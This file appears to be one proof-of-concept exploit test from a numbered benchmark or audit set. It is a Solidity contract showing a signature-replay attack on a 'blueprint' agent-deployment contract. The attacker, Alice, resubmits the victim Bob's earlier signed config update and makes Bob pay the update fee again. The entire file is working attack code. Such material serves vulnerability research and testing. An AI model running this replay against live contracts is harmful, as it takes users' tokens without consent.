// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_439_L01_r1 is ExhibitHarness {
    uint256 internal constant PK = 0xA11CE;
    uint256 internal constant FEE = 100e18;
    string internal constant SERVER = "app.crestal.network";
    string internal constant PROPOSAL = "base64Proposal";
    string internal constant C1 = "config1";
    string internal constant C2 = "config2";

    address internal bob;
    address internal alice;
    bytes32 internal reqID;
    bytes internal sigC1;

    function exploit() internal override {
        bob = vm.addr(PK);
        alice = address(0xA11CE2);

        _victim(bob);
        _attacker(alice);
        _protocol(blueprint.feeCollectionWalletAddress());
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _fundBob();
        _createDeployment();
        _bobUpdateC1();
        _bobUpdateC2();
        _aliceReplay();
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);
    }

    function _fundBob() private {
        mockToken.mint(bob, 1000e18);
        vm.prank(bob);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createDeployment() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(bob);
        reqID = blueprint.createAgentWithTokenWithSig(
            projectId, PROPOSAL, workerAddress, SERVER, address(mockToken), sig
        );
    }

    function _bobUpdateC1() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, C1, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        sigC1 = abi.encodePacked(r, s, v);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqID, C1, sigC1
        );
    }

    function _bobUpdateC2() private {
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfig(
            address(mockToken), projectId, reqID, C2
        );
    }

    function _aliceReplay() private {
        uint256 beforeBal = mockToken.balanceOf(bob);

        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqID, C1, sigC1
        );

        uint256 afterBal = mockToken.balanceOf(bob);
        assertEq(beforeBal - afterBal, FEE, "replay did not charge update fee");
    }
}
